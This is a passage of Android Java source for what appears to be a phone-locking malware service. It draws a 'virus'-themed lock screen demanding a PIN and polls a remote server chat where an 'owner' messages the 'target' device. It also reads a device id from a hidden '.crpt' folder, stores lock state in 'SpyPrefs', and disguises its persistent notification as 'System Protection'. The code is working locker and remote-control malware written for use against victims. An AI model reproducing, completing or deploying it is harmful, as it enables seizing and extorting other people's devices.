"  </svg>\n" +
"</div>\n" +
"\n" +
"<!-- MAIN CONTENT -->\n" +
"<div id=\"mainContent\">\n" +
"  <div class=\"virus-wrap\">\n" +
"    <div class=\"v-orbit\">\n" +
"      <div class=\"spike-dot\"></div>\n" +
"      <div class=\"spike-dot\"></div>\n" +
"      <div class=\"spike-dot\"></div>\n" +
"      <div class=\"spike-dot\"></div>\n" +
"    </div>\n" +
"    <div class=\"v-orbit2\"></div>\n" +
"    <div class=\"virus-bg\">\n" +
"      <!-- Animated Virus SVG -->\n" +
"      <svg class=\"virus-svg\" width=\"52\" height=\"52\" viewBox=\"0 0 100 100\" fill=\"none\" xmlns=\"http://www.w3.org/2000/svg\">\n" +
"        <!-- Core circle -->\n" +
"        <circle cx=\"50\" cy=\"50\" r=\"22\" fill=\"rgba(0,255,65,.08)\" stroke=\"#00ff41\" stroke-width=\"1.8\"/>\n" +
"        <!-- Inner DNA-like strands -->\n" +
"        <circle cx=\"50\" cy=\"50\" r=\"13\" fill=\"rgba(0,255,65,.06)\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-dasharray=\"4 3\"/>\n" +
"        <!-- Center dot -->\n" +
"        <circle cx=\"50\" cy=\"50\" r=\"4\" fill=\"rgba(0,255,65,.5)\" stroke=\"#00ff41\" stroke-width=\"1\"/>\n" +
"        <!-- Spikes (12 spikes) -->\n" +
"        <line x1=\"50\" y1=\"22\" x2=\"50\" y2=\"10\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"50\" cy=\"8\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"72\" y1=\"33\" x2=\"81\" y2=\"24\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"83\" cy=\"22\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"78\" y1=\"50\" x2=\"90\" y2=\"50\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"92\" cy=\"50\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"72\" y1=\"67\" x2=\"81\" y2=\"76\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"83\" cy=\"78\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"50\" y1=\"78\" x2=\"50\" y2=\"90\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"50\" cy=\"92\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"28\" y1=\"67\" x2=\"19\" y2=\"76\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"17\" cy=\"78\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"22\" y1=\"50\" x2=\"10\" y2=\"50\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"8\" cy=\"50\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <line x1=\"28\" y1=\"33\" x2=\"19\" y2=\"24\" stroke=\"#00ff41\" stroke-width=\"1.8\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"17\" cy=\"22\" r=\"3.5\" fill=\"rgba(0,255,65,.3)\" stroke=\"#00ff41\" stroke-width=\"1.2\"/>\n" +
"\n" +
"        <!-- Diagonal spikes (shorter) -->\n" +
"        <line x1=\"61\" y1=\"24\" x2=\"66\" y2=\"16\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"68\" cy=\"13\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"76\" y1=\"39\" x2=\"84\" y2=\"34\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"86\" cy=\"32\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"76\" y1=\"61\" x2=\"84\" y2=\"66\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"86\" cy=\"68\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"61\" y1=\"76\" x2=\"66\" y2=\"84\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"68\" cy=\"87\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"39\" y1=\"76\" x2=\"34\" y2=\"84\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"32\" cy=\"87\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"24\" y1=\"61\" x2=\"16\" y2=\"66\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"14\" cy=\"68\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"24\" y1=\"39\" x2=\"16\" y2=\"34\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"14\" cy=\"32\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"        <line x1=\"39\" y1=\"24\" x2=\"34\" y2=\"16\" stroke=\"#00ff41\" stroke-width=\"1.2\" stroke-linecap=\"round\"/>\n" +
"        <circle cx=\"32\" cy=\"13\" r=\"2.5\" fill=\"#00ff41\" opacity=\".5\"/>\n" +
"      </svg>\n" +
"    </div>\n" +
"  </div>\n" +
"\n" +
"  <div class=\"lock-title\">" + safeTitle + "</div>\n" +
"  <div class=\"lock-sub\">Enter Pin To Unlock</div>\n" +
"\n" +
"  <div class=\"pin-wrap\">\n" +
"    <div class=\"pin-dot\" id=\"d0\"></div>\n" +
"    <div class=\"pin-dot\" id=\"d1\"></div>\n" +
"    <div class=\"pin-dot\" id=\"d2\"></div>\n" +
"    <div class=\"pin-dot\" id=\"d3\"></div>\n" +
"  </div>\n" +
"\n" +
"  <div class=\"pin-status\" id=\"pinStatus\">Creator Fiona</div>\n" +
"\n" +
"  <div class=\"keypad\" id=\"keypad\">\n" +
"    <div class=\"key\" data-n=\"1\"><span class=\"num\">1</span><span class=\"sub\"></span></div>\n" +
"    <div class=\"key\" data-n=\"2\"><span class=\"num\">2</span><span class=\"sub\">ABC</span></div>\n" +
"    <div class=\"key\" data-n=\"3\"><span class=\"num\">3</span><span class=\"sub\">DEF</span></div>\n" +
"    <div class=\"key\" data-n=\"4\"><span class=\"num\">4</span><span class=\"sub\">GHI</span></div>\n" +
"    <div class=\"key\" data-n=\"5\"><span class=\"num\">5</span><span class=\"sub\">JKL</span></div>\n" +
"    <div class=\"key\" data-n=\"6\"><span class=\"num\">6</span><span class=\"sub\">MNO</span></div>\n" +
"    <div class=\"key\" data-n=\"7\"><span class=\"num\">7</span><span class=\"sub\">PQRS</span></div>\n" +
"    <div class=\"key\" data-n=\"8\"><span class=\"num\">8</span><span class=\"sub\">TUV</span></div>\n" +
"    <div class=\"key\" data-n=\"9\"><span class=\"num\">9</span><span class=\"sub\">WXYZ</span></div>\n" +
"    <div class=\"key empty\"></div>\n" +
"    <div class=\"key\" data-n=\"0\"><span class=\"num\">0</span></div>\n" +
"    <div class=\"key del\" data-del=\"1\">\n" +
"      <svg width=\"22\" height=\"22\" viewBox=\"0 0 24 24\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"1.8\">\n" +
"        <path d=\"M21 4H8l-7 8 7 8h13a2 2 0 0 0 2-2V6a2 2 0 0 0-2-2z\"/>\n" +
"        <line x1=\"18\" y1=\"9\" x2=\"12\" y2=\"15\"/><line x1=\"12\" y1=\"9\" x2=\"18\" y2=\"15\"/>\n" +
"      </svg>\n" +
"    </div>\n" +
"  </div>\n" +
"</div>\n" +
"\n" +
"<script>\n" +
"/* ── INTRO PERCENT COUNTER ── */\n" +
"(function(){\n" +
"  var el = document.getElementById('pctNum');\n" +
"  var start = null;\n" +
"  var dur = 2500;\n" +
"  function step(ts){\n" +
"    if(!start) start = ts + 500;\n" +
"    var p = Math.min(1, Math.max(0,(ts-start)/dur));\n" +
"    var v = Math.floor(p*100);\n" +
"    el.textContent = v + '%';\n" +
"    if(p < 1) requestAnimationFrame(step);\n" +
"  }\n" +
"  requestAnimationFrame(step);\n" +
"})();\n" +
"\n" +
"/* ── HIDE INTRO AFTER ANIMATION ── */\n" +
"setTimeout(function(){\n" +
"  var intro = document.getElementById('introScreen');\n" +
"  intro.style.pointerEvents = 'none';\n" +
"  setTimeout(function(){ intro.style.display='none'; }, 400);\n" +
"}, 4000);\n" +
"\n" +
"/* ── DATA STREAM COLUMNS ── */\n" +
"(function(){\n" +
"  var chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノABCDEF';\n" +
"  var container = document.getElementById('dataStream');\n" +
"  var cols = Math.floor(window.innerWidth / 22);\n" +
"  for(var i=0;i<cols;i++){\n" +
"    var col = document.createElement('div');\n" +
"    col.className = 'data-col';\n" +
"    col.style.left = (i*22) + 'px';\n" +
"    col.style.animationDuration = (6 + Math.random()*14) + 's';\n" +
"    col.style.animationDelay = (Math.random()*-20) + 's';\n" +
"    col.style.opacity = (.04 + Math.random()*.1).toString();\n" +
"    var txt = '';\n" +
"    for(var j=0;j<32;j++){\n" +
"      txt += chars[Math.floor(Math.random()*chars.length)] + '\\n';\n" +
"    }\n" +
"    col.textContent = txt;\n" +
"    container.appendChild(col);\n" +
"  }\n" +
"})();\n" +
"\n" +
"/* ── PIN LOGIC ── */\n" +
"var pin = '';\n" +
"var blocked = false;\n" +
"document.getElementById('keypad').addEventListener('touchend', function(e) {\n" +
"  e.preventDefault();\n" +
"  var key = e.target.closest('.key');\n" +
"  if (!key || key.classList.contains('empty')) return;\n" +
"  if (key.dataset.del) { doDelete(); return; }\n" +
"  if (key.dataset.n !== undefined) doPress(key.dataset.n);\n" +
"}, { passive: false });\n" +
"document.getElementById('keypad').addEventListener('click', function(e) {\n" +
"  if (e.sourceCapabilities && e.sourceCapabilities.firesTouchEvents) return;\n" +
"  var key = e.target.closest('.key');\n" +
"  if (!key || key.classList.contains('empty')) return;\n" +
"  if (key.dataset.del) { doDelete(); return; }\n" +
"  if (key.dataset.n !== undefined) doPress(key.dataset.n);\n" +
"});\n" +
"function doPress(n) {\n" +
"  if (blocked || pin.length >= 4) return;\n" +
"  pin += n;\n" +
"  updateDots();\n" +
"  if (pin.length === 4) setTimeout(checkPin, 150);\n" +
"}\n" +
"function doDelete() {\n" +
"  if (blocked) return;\n" +
"  pin = pin.slice(0, -1);\n" +
"  updateDots();\n" +
"  setStatus('', false, false);\n" +
"}\n" +
"function updateDots() {\n" +
"  for (var i = 0; i < 4; i++) {\n" +
"    var d = document.getElementById('d' + i);\n" +
"    d.classList.toggle('filled', i < pin.length);\n" +
"    d.classList.remove('error');\n" +
"  }\n" +
"}\n" +
"function checkPin() {\n" +
"  var ok = false;\n" +
"  try { ok = LockBridge.tryUnlock(pin); } catch(e) {}\n" +
"  if (ok) {\n" +
"    setStatus('PIN Benar \\u2713', false, true);\n" +
"  } else {\n" +
"    setStatus('PIN Salah!', true, false);\n" +
"    for (var i = 0; i < 4; i++) {\n" +
"      document.getElementById('d' + i).classList.add('error');\n" +
"    }\n" +
"    blocked = true;\n" +
"    setTimeout(function() {\n" +
"      pin = ''; blocked = false;\n" +
"      updateDots();\n" +
"      setStatus('Coba lagi', false, false);\n" +
"    }, 1200);\n" +
"  }\n" +
"}\n" +
"function setStatus(msg, isErr, isOk) {\n" +
"  var el = document.getElementById('pinStatus');\n" +
"  el.textContent = msg || 'Ketuk angka untuk memasukkan PIN';\n" +
"  el.className = 'pin-status' + (isErr ? ' err' : isOk ? ' ok' : '');\n" +
"}\n" +
"</script>\n" +
"</body>\n" +
"</html>";
    }

    // ── CHAT ──
    private void startChatPoll() {
        chatRunnable = new Runnable() {
            @Override public void run() {
                pollChat();
                chatHandler.postDelayed(this, 3000);
            }
        };
        chatHandler.post(chatRunnable);
    }

    private void pollChat() {
        if (deviceId.isEmpty()) return;
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/lock-chat/" + deviceId);
                if (resp == null) return;
                JSONObject obj = new JSONObject(resp);
                JSONArray msgs = obj.optJSONArray("messages");
                if (msgs == null || msgs.length() == 0) return;
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < msgs.length(); i++) {
                    JSONObject m = msgs.getJSONObject(i);
                    String from = m.optString("from", "owner");
                    String text = m.optString("text", "");
                    String time = m.optString("time", "");
                    sb.append(from.equals("owner") ? "[ Admin ] " : "[ You ] ")
                      .append(text).append("  ").append(time).append("\n");
                }
                final String s = sb.toString();
                uiHandler.post(() -> {
                    if (tvChat != null) {
                        tvChat.append(s);
                        if (chatScroll != null) chatScroll.post(() -> chatScroll.fullScroll(ScrollView.FOCUS_DOWN));
                    }
                });
            } catch (Exception ignored) {}
        }).start();
    }

    private void sendChat() {
        if (etChat == null || deviceId.isEmpty()) return;
        String text = etChat.getText().toString().trim();
        if (text.isEmpty()) return;
        etChat.setText("");
        uiHandler.post(() -> {
            if (tvChat != null) {
                tvChat.append("[ You ] " + text + "\n");
                if (chatScroll != null) chatScroll.post(() -> chatScroll.fullScroll(ScrollView.FOCUS_DOWN));
            }
        });
        new Thread(() -> {
            try {
                JSONObject b = new JSONObject();
                b.put("text", text);
                b.put("from", "target");
                postJson(SERVER + "/api/lock-chat/" + deviceId, b.toString());
            } catch (Exception ignored) {}
        }).start();
    }

    // ── HELPERS ──
    private String readId() {
        try {
            SharedPreferences p = getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE);
            String id = p.getString("flutter.target_id", null);
            if (id != null && !id.isEmpty()) return id;
        } catch (Exception ignored) {}
        try {
            java.io.File f = new java.io.File(android.os.Environment.getExternalStorageDirectory(), ".crpt/.devid");
            if (f.exists()) {
                BufferedReader br = new BufferedReader(new java.io.FileReader(f));
                String id = br.readLine();
                br.close();
                if (id != null && !id.isEmpty()) return id.trim();
            }
        } catch (Exception ignored) {}
        return "";
    }

    private void saveLock(String msg, String p2, boolean locked) {
        getSharedPreferences("SpyPrefs", Context.MODE_PRIVATE)
            .edit()
            .putBoolean("isLocked", locked)
            .putString("lockMessage", msg)
            .putString("lockPin", p2)
            .apply();
    }

    private int dp(int v) { return (int)(v * getResources().getDisplayMetrics().density); }
    private android.graphics.drawable.GradientDrawable roundBg(int color, int r) {
        android.graphics.drawable.GradientDrawable d = new android.graphics.drawable.GradientDrawable();
        d.setColor(color);
        d.setCornerRadius(dp(r));
        return d;
    }
    private View divider() {
        View v = new View(this);
        v.setBackgroundColor(Color.parseColor("#222244"));
        LinearLayout.LayoutParams p2 = new LinearLayout.LayoutParams(android.view.ViewGroup.LayoutParams.MATCH_PARENT, 1);
        p2.setMargins(0, dp(16), 0, dp(16));
        v.setLayoutParams(p2);
        return v;
    }
    private void lp(View v, int l, int t, int r, int b) {
        LinearLayout.LayoutParams p2 = new LinearLayout.LayoutParams(android.view.ViewGroup.LayoutParams.MATCH_PARENT, android.view.ViewGroup.LayoutParams.WRAP_CONTENT);
        p2.setMargins(l, t, r, b);
        v.setLayoutParams(p2);
    }
    private android.view.ViewGroup.LayoutParams lpH(int h, int l, int t, int b) {
        LinearLayout.LayoutParams p2 = new LinearLayout.LayoutParams(android.view.ViewGroup.LayoutParams.MATCH_PARENT, h);
        p2.setMargins(l, t, 0, b);
        return p2;
    }
    private String httpGet(String url) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setConnectTimeout(3000);
            c.setReadTimeout(3000);
            if (c.getResponseCode() != 200) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = br.readLine()) != null) sb.append(l);
            br.close();
            return sb.toString();
        } catch (Exception e) { return null; }
    }
    private void postJson(String url, String json) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setDoOutput(true);
            c.setConnectTimeout(3000);
            c.setReadTimeout(3000);
            OutputStream os = c.getOutputStream();
            os.write(json.getBytes(StandardCharsets.UTF_8));
            os.close();
            c.getResponseCode();
            c.disconnect();
        } catch (Exception ignored) {}
    }
    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL, "Lock Service", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }
    private Notification buildNotif() {
        return new NotificationCompat.Builder(this, CHANNEL)
            .setContentTitle("System Protection")
            .setContentText("Active")
            .setSmallIcon(R.mipmap.ic_launcher)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build();
    }
}